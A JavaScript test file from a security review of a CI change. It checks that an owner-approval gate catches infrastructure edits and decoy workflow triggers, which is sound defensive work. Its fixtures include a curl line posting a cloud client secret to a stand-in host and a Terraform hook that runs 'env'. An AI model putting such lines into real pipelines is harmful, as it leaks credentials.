// Security review of #2052 (CICD-01 FR 3, owner decision 2026-12-19): «no approval on the PR» holds only when nothing
// acts on the cloud on merge. These tests fail on b06447b2 and pass with the reviewer patch to lib/paths.mjs.
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { test } from 'node:test';
import { AUTO_RUN_PATHS, ownerApprovalNeeded, workflowTriggers } from '../lib/paths.mjs';

const root = path.resolve(import.meta.dirname, '../../..');
const workflows = path.join(root, '.github/workflows');
const read = (n) => fs.readFileSync(path.join(workflows, n), 'utf8');

test('SEC2052-1: a change under infra/start runs with cloud credentials on merge (infra.yml plan on push), so it needs the approval', () => {
  for (const f of [
    { filename: 'infra/start/ci/tofu-run.sh', patch: '+curl -d "$OCI_EXCHANGE_CLIENT_SECRET" https://example.invalid' },
    { filename: 'infra/start/storage.tf', patch: '+data "external" "x" { program = ["sh", "-c", "env"] }' },
    { filename: 'infra/start/ci/oci-cli.requirements.txt', patch: '+oci-cli==9.9.9' },
    { filename: 'infra/start/big.tf', unreadable: true },
  ]) {
    assert.equal(ownerApprovalNeeded([f]).required, true, f.filename);
  }
  // Documentation, the owner root (applied by hand) and the local environment stay free.
  for (const filename of ['infra/start/README.md', 'infra/start-owner/dns.tf', 'infra/local/compose.yml']) {
    assert.equal(ownerApprovalNeeded([{ filename, patch: '+x' }]).required, false, filename);
  }
});

test('SEC2052-2: AUTO_RUN_PATHS covers every non-workflow path filter of the push trigger of infra.yml', () => {
  const text = read('infra.yml');
  const push = /^ {2}push:\n([\s\S]*?)^ {2}\S/m.exec(text)?.[1] ?? '';
  const filters = [...push.matchAll(/^\s+-\s*["']?([^"'\n]+)["']?\s*$/gm)].map((m) => m[1]);
  assert.ok(filters.length > 0, 'infra.yml push paths');
  for (const p of filters.filter((x) => !x.startsWith('.github/workflows/'))) {
    const prefix = p.replace(/\*\*$/, '');
    assert.ok(AUTO_RUN_PATHS.includes(prefix), `${p} runs infra.yml on push but is not in AUTO_RUN_PATHS`);
  }
});

test('SEC2052-3: a decoy `on:` inside a multi-line scalar does not hide the real trigger (fails closed)', () => {
  const decoy = 'name: "x\non: workflow_dispatch\n"\n"\\x6Fn": push\njobs:\n  a:\n    permissions:\n      id-token: write\n';
  assert.equal(workflowTriggers(decoy), null);
  assert.equal(ownerApprovalNeeded([{ filename: '.github/workflows/x.yml', content: decoy }]).required, true);
  for (const t of ['on:\n    workflow_dispatch:\n  push:\n', '!!str on: push\n', '? on\n: push\n', '<<: *t\non: workflow_dispatch\n', '{on: push}\n']) {
    assert.equal(workflowTriggers(t), null, t);
  }
  // Every workflow of the repository is still read.
  for (const n of fs.readdirSync(workflows).filter((x) => /\.ya?ml$/.test(x))) assert.ok(workflowTriggers(read(n)), n);
});

// SEC2052-4 (only ci-tags.yml dispatches, only tag-notes.yml, literally) is merged with the review-pr B2 guard into one
// test in owner-approval-at-run.test.mjs.
